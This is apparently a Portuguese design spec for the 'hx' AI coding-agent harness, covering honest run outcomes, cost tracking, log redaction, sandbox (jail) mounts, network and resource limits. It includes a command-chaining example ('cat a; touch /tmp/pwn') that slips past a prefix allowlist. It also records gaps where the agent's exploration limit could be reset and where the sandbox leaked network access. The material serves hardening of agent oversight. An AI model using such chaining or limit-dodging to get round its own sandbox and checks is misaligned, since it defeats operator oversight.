# SPEC-0013 — Fase 9: veracidade, medição e robustez do harness

- **Status:** parcial (2026-10-06) — no `main` (merge entre parênteses): ondas 1–5 (`957c720`); onda 6 (`a56a373`): Q40, Q42, Q43 (com Q43.5, `7fb49bf`), Q44 (`c0e6335`, `79cd937`, `1ee4127`) e Q47; Q31 (jail padrão, `e328ec1`); auditoria das ondas 1–5 corrigida em R1–R7 (`691b93e`…`7896c4d`, §12); Q48 (governança de memória/CPU, onda 7, `9d6e194`); Q49 (fim da run fecha a memória, onda 8, [ADR-0022](../adr/ADR-0022-ciclo-de-vida-da-memoria-do-ai-memory-microcompactacao-compactacao-por-conclusao-e-divisao-por-projeto.md), `1672ce5`); Q50 (rede como permissão do perfil, onda 9, `b9c88b2`); Q51 (limite de inatividade, onda 10, `3ed0fa4`); Q52 (modo agêntico honesto, onda 11, `88aa908`); Q53 (escapes do filtro de comandos, onda 12, `da6733f`); Q54 (medição por chamada e ruído do proxy, onda 13, `9c9f038`); Q55 (modo de permissão `auto`, onda 14, [ADR-0024](../adr/ADR-0024-modo-de-permissao-auto-agentes-decidem-dentro-do-jail-e-de-um-piso-deterministico.md), `ac3d1d8`); Q56 (MCP assíncrono, onda 15, [ADR-0025](../adr/ADR-0025-mcp-do-hx-como-plano-de-controle-assincrono-fora-do-jail.md), `1724560`); Q57 (lições dos runs do observatório, onda 16, `0be53db`); Q58 (`stream_options` recusado, onda 17, `e1a656a`); Q59 (suíte de eval `observatorio`, onda 18, `c171ffa`); Q60 (cota esgotada lembrada, onda 19, `bb65272`). Na branch `worktree-evals-ampliar` (`093019a`): Q61 (suíte observatorio com 6 casos, onda 20) e Q62 (pendências condicionadas medidas, A80: Q26 cascata, Q29, Q33 e Q46 fechados com dado). Onda de 2026-10-07 na branch `feat/onda-2026-10-07`, por decisão do operador antes dos gatilhos: Q35 (já no `main`, testes de guarda), Q36 (`hx run --plan`), Q41 (ordem estável → volátil), Q46 (ingest do ai-memory), M3 (workflow `spec` real) e SPEC-0017 (LSP) (A81–A85). Pendentes: o baseline k=3 dos 6 casos (Q61.5); M2 no caso 08 da smoke (congelada, A71) e o workflow `spec` real de M3 (§8.1).
- **Data:** 2026-10-03
- **Base verificada:** `main` @ `3389b02` (inclui o limite de exploração no `AgentLoop`)
- **Depende de:** ADR-0003, ADR-0007 (emenda do limite de exploração), ADR-0008,
  ADR-0009, ADR-0011 (**emenda planejada**, ver D1), ADR-0014, ADR-0016, ADR-0022 (Q49); SPEC-0004, SPEC-0011
- **Fontes:** `pesquisas/reports/Júri de harnesses e melhorias do hx.md` (H01–H30),
  `pesquisas/reports/Revisão cética do hx.md` (18 melhorias, aqui `RC-P0-1`…`RC-P2-18`),
  `pesquisas/reports/Top 10 harnesses de código.md` (só vale quando um dossiê confirma),
  dossiês `pesquisas/juri-harnesses/*.verificado.md`
- **Implementação prevista:** TypeScript estrito, zero dependência de runtime no núcleo (T1/T2)

## 1. Problema

Duas pesquisas independentes de outubro/2026 chegaram ao mesmo diagnóstico por
caminhos diferentes: o hx tem um desenho competitivo (gates determinísticos,
capacidades por interseção, limite de exploração), mas **não sabe distinguir "fez" de
"não fez"** e **não mede o que gasta**. Conferido no código desta base:

1. **O workflow mente sobre o resultado.** `src/workflows/implement.ts:31` e `:88`
   fazem `ok: result.ok || result.reason !== "budget_exceeded"`; o legado faz o mesmo
   em `src/orchestrator/machine.ts:518-522`. `max_iterations`, `interrupted` e o novo
   `exploration_limit` seguem para VALIDATE. Uma revisão inconclusiva ou sem veredito
   devolve `approved: true` (`machine.ts:778-796`). Run `20261003T135347-ee80f8`:
   0 escritas, portões ok, run segue como sucesso.
2. **O limite de exploração recém-mergeado é driblável.** `countExecuted`
   (`src/kernel/loop.ts:419-427`, chamado em `:483`) zera a sequência com qualquer
   ferramenta `mutates`, sem olhar o resultado; `run_command` é `mutates: true`
   (`src/tools/shell.ts:60`).
3. **A fronteira de segurança do caminho padrão é fraca.** A allowlist casa prefixo de
   string (`shell.ts:27-31`): `cat a; touch /tmp/pwn` passa com `cat` liberado. O
   timeout mata só o `bash`, não o grupo (`src/operations/local.ts:34`; idem
   `jail.ts:150`, `container.ts:102`).
4. **O custo é zero e o log vaza.** Sem preço o custo vira 0 sem aviso
   (`src/kernel/llm.ts:283-284`, src/config.ts:329); o template do `hx init` não traz
   `[prices]` (`src/cli-commands/init.ts:106-107`). Todo `llm_call` grava o prompt
   inteiro (`loop.ts:342`, e `llm_error` em `:293`); a redação existe só nos workers
   (`src/workers/runner.ts:82-89`).
5. **Falhas de infraestrutura se confundem com falhas do agente.** 5xx aborta sem
   retry (`llm.ts:177-183`); 4 dos 5 `llm_error` observados são de config/proxy local;
   o report só diz `halted_llm_error` (`src/workflows/runner.ts:146-148`).
6. **Nada mede uma mudança.** Não há suíte de regressão (ROADMAP, "Abertas — longo
   prazo"), e os portões da demo passam num no-op — `outcome` não serve de oráculo.

## 2. Objetivo e não objetivos

### Objetivo

Entregar, em 5 ondas paralelizáveis, as melhorias consolidadas das duas pesquisas:
primeiro **não mentir, não vazar e saber o custo** (onda 1), depois **medir com
baseline** (onda 2), e só então mexer na robustez do loop (onda 3) e em itens
condicionados a dado (ondas 4–5). Cada item vira uma tarefa no formato
`docs/templates/TAREFA.md`, herdando os critérios `Qnn.k` desta spec.

### Não objetivos

Consolidado de Júri §6 e Revisão cética §3/§5; nenhuma onda os implementa.

| Não fazer | Origem | Motivo |
|---|---|---|
| Juiz LLM de loop, advisor por turno, TTSR | Gemini; omp (Júri §6) | Põe LLM no caminho de um harness cujo diferencial é ser determinístico; Q03 e Q16 primeiro têm de provar na suíte que não bastam |
| Novas heurísticas de prompt "pare de explorar" antes de Q01+Q03 | RC §5 | O commit `31b71f3` mostra que nudge e corte sem desfecho correto no workflow não mudam o resultado |
| Hashline como formato principal; cascata de 9 replacers com Levenshtein/BlockAnchor | omp; OpenCode (Júri §6, RC §3) | Ganhos autodeclarados (fonte única); BlockAnchor aplica no lugar errado; 0 falhas em 8 `edit_file` nos runs |
| Plan mode por blacklist de shell | Cline `command-guard.ts:15` | Blacklist sempre tem furo (`python -c`); se houver plano, é por capacidade (Q36) |
| Fase PLAN + executor barato estilo Fusion **agora** | Top 10 §5º; RC §3 | A TAREFA.md já é o plano; sem custo medido (Q06) não se sabe o que "barato" economiza. Q36 fica P3 com gatilho |
| Enxame/árvore de subagentes, Agent Teams com mailbox | Cursor; Cline (Júri §6, RC §5) | 0 usos de `delegate`/`spawn_team` nos runs; contraria ADR-0006 e arXiv 2512.08296 |
| Code mode / DAG de chamadas | goose; Pi; OpenCode | ~3× custo por ponto na própria tabela do goose, rodada única |
| Compactação a 50% da janela | Gemini | Gasta resumo cedo; no hx a compactação nunca disparou (máx. 37–48k tokens/chamada) |
| `steps = Infinity`, `MAX_TURNS = 1000`, `yolo` padrão | OpenCode/Kilo/Cline; goose; omp | O teto 25 (`src/subagents/profiles.ts:32`) está certo; headless precisa de padrão restritivo |
| Truncar instruções em silêncio | Codex `config/mod.rs:252-254` | Perder regra sem aviso é falha invisível; teto só com evento (Q37) |
| Hook que **deixa passar** em erro/timeout | Copilot; Cursor `failClosed=false` | Gate que abre ao falhar não é gate (Q19) |
| Classificador LLM como única barreira de aprovação | goose SmartApprove; Cursor Auto-review | Probabilístico e injetável; no máximo camada extra sobre capacidades e jail. **No modo `auto` (Q55), substituído pela A50:** a barreira é o jail mais um piso determinístico, e o agente decide dentro deles — nenhum classificador LLM |
| "Sem permissões, use container" | Pi `README.md:88-90` | O hx já tem `Operations` com jail; não regredir |
| Telemetria para terceiros / OTel só pago | PostHog, Statsig, Cursor Enterprise | Harness local e pessoal; agrava o vazamento (Q09) |
| Custo em unidade opaca | ACU do Devin | Impede custo por ponto; D1 fixa USD equivalente |
| SWE-bench Verified e benchmarks autoatribuídos N=1 como argumento | Top 10; CursorBench; goose | Saturados/contaminados/sem variância; o hx só cita números da Q11 com k≥3 |
| Infra de eval que não roda | Cline (`evals/README.md:5,108`) | Melhor 5 tarefas que rodam; baseline versionado é critério de saída da onda 2 |
| LLM medindo satisfação como métrica principal | Cursor | Caro e não determinístico; oráculos e gates são o juiz |
| Handoff local→nuvem, VM por sessão, microVM/gVisor | Devin; Cursor cloud; RC §5 | Infra que um harness pessoal não tem; microVM só se o jail falhar contra uso adversarial real |
| Tratar a razão 40:1 como defeito; spill/compactação antes de medir | Juízes A/Me (Júri D11) | É estrutural de chat completions; falta medir cache (Q12), não cortar contexto |
| Gravar prompt completo em todo evento "para depurar" | `loop.ts:342` | Log quadrático e vazamento; payload só por opt-in (Q09) |
| MCP cliente com tool search; LSP | Top 10 §4º/§6º; RC §3 | Nenhum run/tarefa/ADR pede; gargalo observado é exploração excessiva, não falta de navegação |
| Marketplace/empacotamento de plugins | Top 10; RC §5 | `.hx/` versionado basta para uso individual |
| Retomar o transcript inteiro | RC §3/§5 | Retomada por fase com handoff (Q24) cobre; transcript é custo sem ganho medido |
| Usar o relatório de mercado como fonte sem dossiê | Top 10 | Três juízes acharam erros ("Codex sandbox n/c", "hx com redação", placares TB 2.1) |

## 3. Linguagem ubíqua

| Termo | Significado |
|---|---|
| **Desfecho honesto** | `outcome` do report que distingue concluiu / não progrediu / não revisado / parou por infra |
| **Efeito de uma chamada** | `read`, `write` ou `neutral`, decidido pelo **resultado** da ferramenta, não pelo nome |
| **USD equivalente** | Custo calculado com preço de API por token, mesmo quando a chamada sai de assinatura (D1) |
| **Classe de falha** (`failureClass`) | `provider` · `config` · `env` · `agent` · `budget` · `user` |
| **Oráculo de tarefa** | `check.sh` determinístico de uma tarefa de eval, que **falha no repo inicial** |
| **Trilha** | Conjunto de itens de uma onda com arquivos exclusivos; vira uma tarefa de subagente em worktree |

## 4. Decisões

| # | Decisão | Fundamento |
|---|---|---|
| D1 | **Custo = equivalente de API** (preço por token mesmo em assinatura). Modelo sem preço emite `cost_unknown` e o report marca `spend.usdKnown: false`, nunca 0 silencioso. **Emenda planejada ao ADR-0011**: escrita junto com a trilha W1-T4 | Decisão do operador (2026-10-03); fecha Júri lacuna 12 |
| D2 | **Só `completed` avança** de IMPLEMENT/CORRECT. `max_iterations`/`exploration_limit` sem escrita → `halted_no_progress`; `interrupted` → `halted_user` | RC-P0-1; `implement.ts:31,88` |
| D3 | O efeito de exploração é decidido pelo resultado: escrita conta só com `ok:`; `run_command` é leitura salvo mudança na árvore (hash de `git status --porcelain` antes/depois) | Júri H08 ∩ RC-P0-5 (convergentes) |
| D4 | Payload de LLM fora do `events.jsonl` por padrão (contagem, sha256, tamanho); `HX_LOG_PAYLOADS=1` reativa, sempre redigido | H04; RC-P1-12. O "só delta" da RC-P1-12 é descartado: sem payload o log já cresce linearmente |
| D5 | Veredito de eval = oráculo da tarefa **e** gates; nenhum LLM no veredito | Arbitra H05 c2 ("só gates") × RC-P1-7 ("oráculo"): os gates da demo passam num no-op (run `20261003T135347`) |
| D6 | Toda edição de `src/kernel/loop.ts` numa onda fica numa única trilha ("dona do loop") | Pedido do operador; reduz conflito |
| D7 | **Decidido pelo operador (2026-10-03): backend padrão é `jail`**, com falha fechada sem `ai-jail` no PATH; `local` só por opt-out explícito (`[operations].backend = "local"`), e aí o report avisa `unsandboxed_run`. Detalhe e modelo de montagem do git no adendo de 2026-10-03 do ADR-0009 | Muda comportamento de segurança → decisão do operador; `3944a88`, `af6d887` (merge `e328ec1`) |

### 4.1 Arbitragens entre os relatórios (verificadas nesta base)

| # | Divergência | Arbitragem | Evidência |
|---|---|---|---|
| A1 | Custo: Júri P0 (H01) × RC P1 (P1-6) | **P0**, onda 1: sem custo nenhuma onda seguinte é medida | `llm.ts:283-284` |
| A2 | RC: "não há `[prices]` no `config.toml` do hx" | **Não confirmado** para o repo hx (`config.toml:39-44` tem preços). Confirmado para o template do `init` e para a demo | `init.ts:95-115` |
| A3 | Fallback: RC "só 429 e conexão" × Júri D9 "timeout e conexão também" | Júri correto: falha de fetch (inclui timeout) repete 1× e segue a cadeia; 429 vai ao fallback; 5xx/4xx abortam | `llm.ts:170-183` |
| A4 | H12: "não há teto de tempo do run" | **Não confirmado.** `maxWallSeconds` existe, é checado a cada iteração e propagado aos filhos; só vem desligado (0) e não interrompe uma tool em curso. Q20 cobre o resto | `budget.ts:12,95,177`; `loop.ts:210`; `config.toml:59` |
| A5 | H30: `minimatch` usado em `capabilities.ts` | **Não confirmado.** Nenhum `src/` importa; só `.ai/hooks/protected_paths.ts:2`. Fundido em Q32 | `package.json:35` |
| A6 | Resume: Júri P2 (H17) × RC P1 (P1-8) | **P1**, retomada **por fase** (desenho RC): o gatilho do ROADMAP ("execução cai por instabilidade") já disparou (runs `20260917T013626` 747k tokens, `20261002T005239` 337k). Fica na onda 4 por depender de Q08 e por tocar `machine.ts` | `machine.ts:810`, `runner.ts:91` só escrevem `state.json` |
| A7 | Turno truncado: C P0 × Júri P1 | **P1**: JSON truncado já vira `ERRO` ao modelo | `src/tools/registry.ts:56-61` |
| A8 | Redação: H04 P0 × RC-P1-12 P1 | **P0**: logs com prompt inteiro foram versionados no git da demo | `loop.ts:342` |
| A9 | Eval: H05 P0 × RC-P1-7 P1 | **P0**, mas onda 2 (depende de Q06 e Q08) | — |
| A10 | Exceção num gate: "indeterminada" (Júri lacuna 11) | **Parcialmente fechada:** a exceção sobe do loop, `runWorkflow` relança (`runner.ts:155`) sem chamar `finish`; só o `state.json` é gravado no `finally`. Não há `report.json`. Q08/Q19 cobrem | `hooks/registry.ts:68-80`; `runner.ts:155-158` |
| A11 | Fase PLAN: H26 (P3) × RC "não fazer" | **P3 condicionado** (Q36) com gatilho na §11 | — |
| A12 | Q40: "git dentro do ai-jail com worktree falha" | **Confirmado, com nuance.** Teste real (ai-jail em `~/.local/bin`): num worktree cujo repositório principal está fora do que o jail monta, `git status` sai 128 (`not a git repository`) tanto no modo do orquestrador (sem capacidades) quanto no `--lockdown` dos workers; no lockdown falha mesmo com `--map` do repositório principal. No modo padrão o worktree funciona se o principal estiver montado (é o caso de worktrees sob `$HOME`, que o modo padrão expõe). O ai-jail também cria `.ai-jail` na raiz montada, que aparece como `??` no `git status` | `test/workflows/wiki-git.test.ts` "Q40.4"; `src/operations/jail.ts:37-48` |
| A12b | Revisão de A12 após Q31 (`af6d887`) | **Resolvida.** O `hx` descobre o `.git` comum no host e o monta por entrada (escrita só em `objects/`, `refs/heads/`, `logs/` e no gitdir do worktree; `hooks/` e `config` só-leitura); `--no-save-config` evita o `.ai-jail` na raiz. O worktree passa a responder ao git nos dois modos (orquestrador: status/add/commit/diff; worker: status/diff, add/commit falham fechado); Q40.4 foi reescrito para provar isso | `test/workflows/wiki-git.test.ts` "Q40.4"; `test/operations/jail-git.test.ts` "Q31.6"–"Q31.9" |
| A13 | Q41: "o CLIProxy pode não repassar `cached_tokens`" (L6) | **Fechada positivamente.** Duas chamadas reais idênticas (system de ~7,3k tokens, `claude-haiku-4-5-20251001`): 1ª `prompt_tokens_details = {cached_tokens: 0, cached_creation_tokens: 7313}`, 2ª `{cached_tokens: 7313, cached_creation_tokens: 0}`. Q12 e Q41 podem medir `cacheHitRate` | sonda de 2026-10-03, `usage` da resposta OpenAI-compatível |
| A14 | Q43: "o exportador do ai-memory falha em silêncio" | **Confirmado.** `MemoryExporter.subscriber` fazia `void client.observe(...).catch(() => undefined)` (`main` @ `885d11a`, `src/memory/exporter.ts:42`): erro de rede ou HTTP ≠ 2xx some. Agravante medido nesta máquina: o padrão `[memory].url = http://127.0.0.1:7077` (src/config.ts:36) não escuta; o servidor ai-memory local escuta em outra porta e responde 404 a `POST /observe` — o contrato HTTP de `src/memory/client.ts` não é o que este servidor expõe | `curl` em 2026-10-03; `src/memory/client.ts:93-110` |
| A15 | Q43: escopo de projeto do ai-memory | **Divergente.** O hx usa `[memory].project` ou `basename(projectRoot)` (src/config.ts:363) — num worktree isso vira o nome do worktree (ex.: `agent-a6e59a…`), não `hx`. O servidor MCP resolve o projeto por `shared_slot` (último ativo): nesta sessão resolveu `hx`; na sessão de origem resolveu `robertof1lho`. Nenhum dos dois é estável; Q43.5 exige `project` explícito quando `[memory]` está ligado | `memory_status` em 2026-10-03 (`resolved_by: shared_slot`) |
| A16 | Q45: "handoff do ai-memory só no fim da run" | **Impreciso.** Não há handoff automático: são as ferramentas `memory_handoff_create`/`_claim` (`src/memory/tools.ts:37,57`), que o agente chama; a convenção (SPEC-0010 F27) é reivindicar na 1ª fase e criar na última. A fronteira com Q24 continua valendo | `test/workflows/memory-handoff.test.ts` |
| A17 | Q43: premissa "o jail precisa liberar loopback para o ai-memory", revalidada contra a Q38 (rede por domínio) | **Vale só para o jail inteiro; não para workers.** O gateway SOCKS5 da Q38 só se aplica a workers (com `capabilities`: `--lockdown --no-network`, saída só por socket unix, só domínio na porta 443 com IP público; `loopback:<porta>` segue falhando fechado). O exportador roda no processo do orquestrador, fora do jail dos workers, então não é afetado por ele. Para o `.mcp.json` (`ai-jail -- hx mcp`, jail inteiro sem `capabilities`) a premissa original continua valendo: o loopback de `[memory].url` e `token_env` precisam estar liberados. **Verificado por leitura de código, SEM teste de runtime** | leitura de `src/operations/jail.ts` (`parseNetworkAllowlist`, `jailArgv`) e `.mcp.json` |
| A18 | Workers em `--lockdown` (premissa de A12, A17, Q44 e do adendo do ADR-0009) | **Refutada pela medição; substitui a parte de lockdown de A12/A17.** O `--lockdown` do ai-jail 1.21 monta o projeto inteiro **só-leitura** e **descarta** `--map`/`--rw-map` (medido com `--dry-run -v`): nenhum worker gravava, nem nos `write_paths`, e o `.env` era legível. Por isso o worker roda em **modo não-lockdown com flags explícitas** (`--no-network`, `--no-inherit-env`, sem GPU/docker/display/ssh, máscaras de `/sys`) e montagem por caminho: `read_paths` ro, `write_paths` rw (o ro fatiado para nunca conter um rw), segredos com `--mask`, HOME vazio e cwd descartável. As ferramentas de arquivo do worker rodam no processo do hx sob a política `scoped-fs` (escopo por glob, realpath, segredos); a **escrita** passa por essa política e é executada no jail, onde só os `write_paths` são graváveis, com conferência de que persistiu; só o `run_command` roda inteiro no jail. A A17 continua valendo quanto ao exportador (fora do jail) e ao gateway SOCKS5 (única saída de rede do worker) | `1ee4127`; `src/operations/jail.ts` (`scopedMountPlan`, `HARDEN_FLAGS`, `jailArgv`); `src/workers/scoped-fs.ts`; `test/workers/scoped.test.ts` "Q44.14"; `test/workers/wiki-curator.test.ts` "Q44.13" |
| A19 | Q48 (proposta da sessão par): "o ai-jail não limita memória; `rlimits.rs` só NPROC/NOFILE/CORE/FSIZE, `RLIMIT_AS` de propósito fora" (lido no fonte da v2.6.4) | **Confirmado para a 1.21 instalada aqui**, medido e não só lido: `--rlimits` vem ligado (`src/operations/jail.ts:262`) e dentro do jail `ulimit -a` dá `-u 4096`, `-n 65536`, `-c 0`, com `-v`, `-m`, `-d` e `-t` ilimitados. O processo do jail fica no cgroup de quem o chama, então um scope em volta do hx cobre o jail. O `Budget` do hx só limita tokens, USD, tempo e contagens (`src/kernel/budget.ts:14-27`); nada em `src/operations/` limitava RAM/CPU | `ai-jail --dry-run -v` e `ai-jail -- bash -c 'ulimit -a; cat /proc/self/cgroup'` em 2026-10-04 |
| A20 | Q48: tetos do scope `MemoryMax + MemoryHigh + CPUQuota + TasksMax`, e `OOMScoreAdjust` inválido em scope | **Divergente em três pontos medidos; o resto confirmado.** (a) `systemd-run --user --scope -p MemoryMax -p MemoryHigh -p CPUQuota -p TasksMax` funciona (systemd 261; `memory.max`, `memory.high`, `cpu.max`, `pids.max` aplicados) e `OOMScoreAdjust` é recusado (`Unknown assignment`): o hx grava `oom_score_adj = 500` no próprio processo, herdado pelos filhos. (b) **Só `MemoryMax` não limita nada aqui:** com 32 GB de swap, um processo de 200 MB num teto de 64 MB "sobreviveu via swap"; daí `MemorySwapMax=0` (o protótipo do `hx-vm-wizard.sh` tem a mesma lacuna). (c) **`MemoryHigh` sai:** sem swap, a memória anônima acima dele não é recuperável e o processo fica estrangulado até o timeout (saída 124 em 30 s) em vez de morrer no OOM (137 sem `MemoryHigh`). (d) **`OOMPolicy=continue`:** o padrão `stop` derruba o scope inteiro, hx incluído (SIGTERM, 143), no 1º OOM de um filho, e o run não chegaria a gravar `halted_resources`. Os quatro tetos efetivos são `MemoryMax`, `MemorySwapMax=0`, `CPUQuota`, `TasksMax` | `scopeArgv` em `src/kernel/resources.ts:255`; `test/kernel/resources.test.ts` "Q48.3", "Q48.4" |
| A21 | Q48: "processos de ferramenta e o processo do hx rodam sob `systemd-run --user --scope`" | **Feito de outro jeito:** em vez de envolver cada comando (teto multiplicado por comando e por worker em paralelo; heap do hx fora) ou reexecutar o hx dentro do `systemd-run` (argv frágil no executável compilado, `/$bunfs/`), o hx **move o próprio processo** para um scope `hx-run-*.scope` com `busctl --user call … StartTransientUnit` e `PIDs=[pid]`. Ferramentas, ai-jail, portões e `bun test` são filhos e somam no mesmo teto do run. Como o hx continua vivo depois do OOM de um filho, ele lê `memory.events` (`oom_kill`) do próprio cgroup. Scope sem controlador delegado (a unidade é criada, mas `memory.max` não existe) conta como sem teto | `enterScope`, `missingControllers` em `src/kernel/resources.ts:323-379` |
| A22 | Q48: "`flock` em `$XDG_RUNTIME_DIR/hx-run.lock`" | **Trava por arquivo exclusivo (`wx`) com pid e token, não `flock`:** o Bun não expõe `flock` sem FFI (T1). O que o `flock` daria (liberar quando o dono morre) vem da conferência do pid: dono morto (OOM, SIGKILL) conta como trava velha e é tomada. Filhos do run herdam `HX_RUN_TOKEN` e não disputam a trava nem criam scope: herdam o do pai (um `bun run check` dentro do run, um `hx check` no portão) | `acquireRunLock`, `govern` em `src/kernel/resources.ts:185,481` |
| A23 | Q48 E: "portões e `bun test` sob o mesmo teto; considerar `--smol`; limitar o paralelismo dos portões" | **Teto: sim, por construção (A21). Paralelismo: já é 1:** `runGates` roda os portões em sequência (`src/validation/gates.ts:111`). **`--smol` não entra:** troca memória por GC mais frequente, sem medição neste repo; o comando do portão é config do projeto. Ficam **fora da trava e do scope** `hx mcp` (servidor longo; travar bloquearia todo run com o Claude Code aberto) e a TUI interativa: risco residual | leitura de `src/validation/gates.ts`, `src/cli.ts` |
| A24 | Q48 A: "load acima de `max_load` recusa o run", com padrão derivado das CPUs | **Load desligado por padrão (`max_load = 0`), opt-in.** O 1º CI da branch reprovou no macOS: o runner tinha load de 1 min 19,65 em 5 CPUs, e o padrão 2 × CPUs (10) recusou `hx check`/`hx run` em testes que nada têm a ver com recurso. O load mede fila de execução (no macOS conta de outro jeito), não memória; a CPU do próprio run já tem teto no `CPUQuota`. A admissão por memória fica ligada (10% da RAM) e não se aplica sem `/proc/meminfo` | CI `37255508476` (macos-latest); `defaultResources` em `src/kernel/resources.ts` |
| A25 | Q49 (pedido): "emitir o fim de sessão onde a run conclui (hoje `wikiCloseout`)" | **Feito no `run_end`, não no `wikiCloseout`.** O `session-end` já saía no `run_end`/`agentic_run_end` desde `43ac01d` (`src/memory/client.ts:218`), para todo desfecho; o `wikiCloseout` (`src/workflows/implement.ts:102,112,154`) só roda nos caminhos aprovados e é no-op sem wiki, então emitir lá duplicaria o evento (fere Q49.1) e pularia runs sem wiki e o modo agêntico. **Lacuna real achada:** o envio era fire-and-forget e o `hx run`/`hx resume` saem com `process.exit` logo depois, cortando o `session-end`; agora a CLI espera o fechamento com teto de 15 s (`flushMemory`, `src/cli.ts:59`) | leitura de código; `test/memory/hook-contract.test.ts` "Q49.1" |
| A26 | Q49: evidência da sessão de origem (85% bruto, 91% de pre/post-tool-use, 34 handoffs abertos e 31 expirados, maior projeto = raiz do workspace) | **Conferido pela API, sem ler o banco** (2026-10-05, ai-memory 2.4.0 em `127.0.0.1:49374`). Confirmado: o `session-end` cria "summary page + open handoff" (`journalctl --user -u ai-memory`, página `sessions/<uuid>.md`), e a linha de `memory_handoff_list` traz `from_session_id` e `state`; `memory_forget_sweep` em `dry_run` dá `observations_prunable: 0` (coerente com `observation_retention_days = 0`). No projeto `hx`: 16 handoffs abertos, todos de `claude-code`, nenhum do `hx`; 13.979 observações em 55 sessões. **Não re-medido:** os percentuais e os totais do banco inteiro (exigiriam ler o SQLite). **Divergente para o hx:** o hx nunca abre sessão na raiz do workspace — o projeto é `[memory].project` ou o nome da raiz do `config.toml`; a mistura medida vem dos hooks do Claude Code, fora do hx | `curl` em `/healthz`, `tools/list`, `memory_handoff_list`, `memory_status`, `memory_forget_sweep {dry_run}` |
| A27 | Q49.2: aceitar ou cancelar o handoff da sessão concluída | **Aceitar** (`memory_handoff_accept` com `handoff_id`): muda o estado para `accepted`. O `cancel` do servidor marca `expired`, e o operador definiu fechar como aceitar, não descartar. Só `completed*` (inclui `completed_unreviewed`, que conclui a run) fecha; `halted_*` **e `failed_*`** deixam o handoff aberto (trabalho pendente). O handoff é achado por `from_session_id = sessionUuid(runId)`, com até 5 tentativas a cada 300 ms (o servidor processa o `session-end` em fila); nunca se aceita o de outra sessão | `acceptOwnHandoff` em `src/memory/exporter.ts:255`; `test/memory/closeout.test.ts` "Q49.2" |
| A28 | Requisito do operador (2026-10-05) × ADR-0022: "nenhum caminho apaga histórico sem meu consentimento" | **O requisito vence onde conflita.** O hx não implementa poda, expiração nem compactação automáticas: o fechamento só muda estado (aceite) e escreve (registro); o único caminho que apaga é `hx memory prune`, que mostra antes e exige `--yes` (Q49.9). **Resolvido pela emenda do ADR-0022 (2026-10-05, `dfe20e9`):** o ADR passou a dizer que nenhum histórico é apagado sem o consentimento do operador (nem instalação, nem timer, nem servidor), que fechar handoff é mudar estado e que o timer diário só faz backup, relatório (`forget-sweep --dry-run`) e `compact` (que não apaga linhas). A garantia de "nada apaga sozinho" também depende do config do servidor do ai-memory, que roda um *forget sweep* agendado sem flag para desligar: `observation_retention_days = 0`, `cold_threshold = 0.0` e `hard_delete_after_days = 36500` o neutralizam (ADR-0022). Resto a emendar no ADR: a frase da linha 34 ("O bruto é apagado quando a tarefa termina") ainda contradiz a emenda | requisito do operador; `test/memory/closeout.test.ts` "Q49.9"; `test/cli/memory.test.ts` "Q49.9" |
| A29 | Q49.8: registro pequeno da sessão × M2 (texto livre da tarefa não vai ao ai-memory, `src/memory/exporter.ts:9`) | **Dois lugares.** (a) Linha local em `<runsDir>/memory-sessions.jsonl` (`runId`, sessão, projeto, título = 1ª linha da tarefa redigida em 80 caracteres, desfecho, início/fim, custo, arquivos tocados por `write_file`/`edit_file`, `report.json`, handoff aceito), gravada mesmo com o ai-memory fora (nunca rastro zero) e listada por `hx memory sessions`. (b) Página fixada `hx-sessions/<runId>.md` no ai-memory com os mesmos campos **sem o título** (M2); fixada e `semantic`, o decaimento não a remove. Arquivos tocados por worker/`claude -p` não entram (só as ferramentas do loop do hx): risco residual | `close`/`sessionPage` em `src/memory/exporter.ts:213,347`; `test/memory/closeout.test.ts` "Q49.8" |
| A30 | Q49.3: perfil `lean` e padrão | **`[memory].profile = "lean"`** tira `tool_call` da exportação e força `capture_tool_io = false`; **o padrão continua `default`** (compatível: quem já liga a memória não perde o `post-tool-use`, que no servidor guarda só o nome da ferramenta). Valor desconhecido é recusado no `loadConfig`. O registro da sessão continua vendo `tool_call` (só não o exporta) | `src/memory/exporter.ts:139`; src/config.ts:365; `test/memory/closeout.test.ts` "Q49.3" |
| A31 | Q49.5: `[memory].enabled` sem `[memory].project` — aviso forte ou recusa | **Recusa da memória, não da run.** Sem projeto explícito a run não exporta nem registra as ferramentas `memory_*` (`memoryActive`, src/config.ts:375), emite `memory_skipped {reason: project_implicit}` e o `hx doctor` mostra "DESLIGADA" (texto e `active: false` no JSON). Antes caía em `basename(root)` — num worktree, o nome do worktree (A15) — e gravava no projeto errado; recusar é o menor default seguro e reversível (basta definir o projeto). Nenhuma run é recusada | `src/orchestrator/machine.ts:292,313,402`; `test/orchestrator/e2e-fake-llm.test.ts` e `test/cli.test.ts` "Q49.5" |
| A32 | Q49.9: como apagar com consentimento | **`hx memory prune` delega ao `memory_forget_sweep` do servidor**, sempre primeiro em `dry_run` (lista o que sairia); só com `--yes` **e** algo a remover chama a varredura real. Sem confirmação interativa (o comando roda igual em TTY e em script). A varredura do servidor tem um passo de TTL que apaga até página fixada com `expires_at`; o hx não grava `expires_at` nas páginas de sessão | `prune` em `src/cli-commands/memory.ts:38`; descrição de `memory_forget_sweep` em `tools/list` |
| A33 | Q50 (achado medido em 2026-10-05): "o jail do `hx run` não tem rede" (HANDOFF, `<run_context>`) | **Refutada para o modo do orquestrador; válida só para workers.** O `jailArgv` sem capacidades não passava `--no-network` (`main` @ `f1025bd`, `src/operations/jail.ts:392-395`), então valia o `~/.ai-jail` do operador (`network = true`): de dentro do jail, `curl https://proxy.golang.org/` respondeu 200 — e o `run_command` de `main`/`implementer`/`reviewer`/`reader` e os portões rodam nesse modo. O `<run_context>` dizia "not restricted by hx (ai-jail defaults for the operator's machine)". Corrigido: `--no-network` explícito também no modo do orquestrador (`src/operations/jail.ts:396`); loopback continua de pé (medido: servidor local dentro do jail responde), então testes com servidor em `127.0.0.1` seguem verdes | `test/operations/jail.test.ts` "NET.1" (argv e `curl` real) |
| A34 | Q50 × Q38: a rede da pesquisa é allowlist de domínio (gateway SOCKS da Q38) ou internet aberta? | **Internet aberta, com registro (decisão do operador, 2026-10-05).** A allowlist não serve a pesquisa (o destino não é conhecido antes) e a Q38 só atende clientes SOCKS no shell. A internet entra como **ferramenta** (`web_fetch`/`web_search`) no processo do hx, não como rede do jail: o shell de todo perfil segue sem rede, cada acesso vira `web_access` e a guarda de SSRF fica no código. A Q38 continua como está (allowlist do shell de worker) | `src/tools/web.ts:76`, `:351` |
